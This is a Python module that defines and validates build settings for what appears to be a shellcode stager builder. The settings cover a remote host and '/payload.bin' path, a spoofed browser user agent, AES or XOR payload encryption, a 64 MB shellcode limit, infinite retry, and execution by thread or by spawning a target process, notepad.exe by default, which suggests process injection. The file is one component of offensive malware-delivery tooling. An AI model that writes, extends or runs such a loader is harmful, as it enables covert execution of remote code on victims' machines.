"""Build configuration model and validation."""

from __future__ import annotations

import dataclasses
import re
from dataclasses import dataclass
from typing import Any, Optional

from .crypto import AES_KEY_SIZE, ALGORITHM_IDS, generate_key

DEFAULT_USER_AGENT = (
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 "
    "(KHTML, like Gecko) Chrome/124.0.0.0 Safari/537.36"
)
DEFAULT_TARGET_PROCESS = r"C:\Windows\System32\notepad.exe"
MAX_SHELLCODE_BYTES = 64 * 1024 * 1024

METHOD_IDS = {"self": 0, "thread": 1, "spawn": 2}

_HEADER_NAME_RE = re.compile(r"^[A-Za-z0-9!#$%&'*+.^_`|~-]+$")


class ConfigError(ValueError):
    """Raised when a build configuration is invalid."""


def parse_hex_key(value: str) -> bytes:
    cleaned = "".join(value.split())
    if cleaned.lower().startswith("0x"):
        cleaned = cleaned[2:]
    if not cleaned:
        return b""
    try:
        return bytes.fromhex(cleaned)
    except ValueError as exc:
        raise ConfigError(f"key is not valid hex: {exc}") from exc


def parse_header_arg(value: str) -> tuple[str, str]:
    if ":" not in value:
        raise ConfigError("header must be in 'Name: Value' format")
    name, header_value = value.split(":", 1)
    name = name.strip()
    header_value = header_value.strip()
    if not name:
        raise ConfigError("header name must not be empty")
    return name, header_value


def _check_printable(field: str, value: str, *, allow_empty: bool = False) -> None:
    if not value:
        if allow_empty:
            return
        raise ConfigError(f"{field} must not be empty")
    if any(ord(ch) < 0x20 or ord(ch) == 0x7F for ch in value):
        raise ConfigError(f"{field} contains control characters")


@dataclass
class BuildConfig:
    host: str = "127.0.0.1"
    port: int = 8080
    path: str = "/payload.bin"
    https: bool = False
    user_agent: str = DEFAULT_USER_AGENT
    header_name: str = ""
    header_value: str = ""
    encryption: str = "aes"
    key: Optional[bytes] = None
    method: str = "thread"
    target_process: str = DEFAULT_TARGET_PROCESS
    retry_delay_ms: int = 5000
    max_attempts: int = 0
    debug: bool = False

    def validate(self) -> None:
        _check_printable("host", self.host)
        if any(ch.isspace() for ch in self.host):
            raise ConfigError("host must not contain whitespace")
        if len(self.host) > 253:
            raise ConfigError("host is too long")

        if isinstance(self.port, bool) or not isinstance(self.port, int):
            raise ConfigError("port must be an integer")
        if not 1 <= self.port <= 65535:
            raise ConfigError("port must be between 1 and 65535")

        _check_printable("path", self.path)
        if not self.path.startswith("/"):
            raise ConfigError("path must start with '/'")
        if any(ch.isspace() for ch in self.path):
            raise ConfigError("path must not contain whitespace (percent-encode it)")

        _check_printable("user_agent", self.user_agent)
        if len(self.user_agent) > 512:
            raise ConfigError("user_agent is too long")

        if bool(self.header_name) != bool(self.header_value):
            raise ConfigError("header_name and header_value must be set together")
        if self.header_name:
            if not _HEADER_NAME_RE.match(self.header_name):
                raise ConfigError("header_name contains invalid characters")
            _check_printable("header_value", self.header_value)
            if len(self.header_value) > 2048:
                raise ConfigError("header_value is too long")

        if self.encryption not in ALGORITHM_IDS:
            raise ConfigError(f"unknown encryption: {self.encryption!r}")
        if self.encryption == "aes" and self.key is not None:
            if len(self.key) != AES_KEY_SIZE:
                raise ConfigError("AES-256 requires a 32-byte key (64 hex chars)")
        if self.encryption == "xor" and self.key is not None:
            if not 1 <= len(self.key) <= 256:
                raise ConfigError("XOR key must be between 1 and 256 bytes")

        if self.method not in METHOD_IDS:
            raise ConfigError(f"unknown execution method: {self.method!r}")
        if self.method == "spawn":
            _check_printable("target_process", self.target_process)
        elif self.target_process:
            _check_printable("target_process", self.target_process, allow_empty=True)

        if isinstance(self.retry_delay_ms, bool) or not isinstance(
            self.retry_delay_ms, int
        ):
            raise ConfigError("retry_delay_ms must be an integer")
        if self.retry_delay_ms < 100:
            raise ConfigError("retry delay must be at least 100 ms")
        if self.retry_delay_ms > 86_400_000:
            raise ConfigError("retry delay is too large")

        if isinstance(self.max_attempts, bool) or not isinstance(self.max_attempts, int):
            raise ConfigError("max_attempts must be an integer")
        if self.max_attempts < 0:
            raise ConfigError("max_attempts must be >= 0 (0 = infinite)")

    def resolved(self) -> "BuildConfig":
        """Return a validated copy with an encryption key generated if needed."""
        config = dataclasses.replace(self)
        if config.encryption == "none":
            config.key = b""
        elif not config.key:
            config.key = generate_key(config.encryption)
        config.validate()
        return config

    def public_dict(self) -> dict[str, Any]:
        return {
            "host": self.host,
            "port": self.port,
            "path": self.path,
            "https": self.https,
            "user_agent": self.user_agent,
            "encryption": self.encryption,
            "key_bytes": len(self.key) if self.key else 0,
            "method": self.method,
            "target_process": self.target_process,
            "retry_delay_ms": self.retry_delay_ms,
            "max_attempts": self.max_attempts,
            "debug": self.debug,
            "uses_custom_header": bool(self.header_name),
            "header_name": self.header_name,
        }
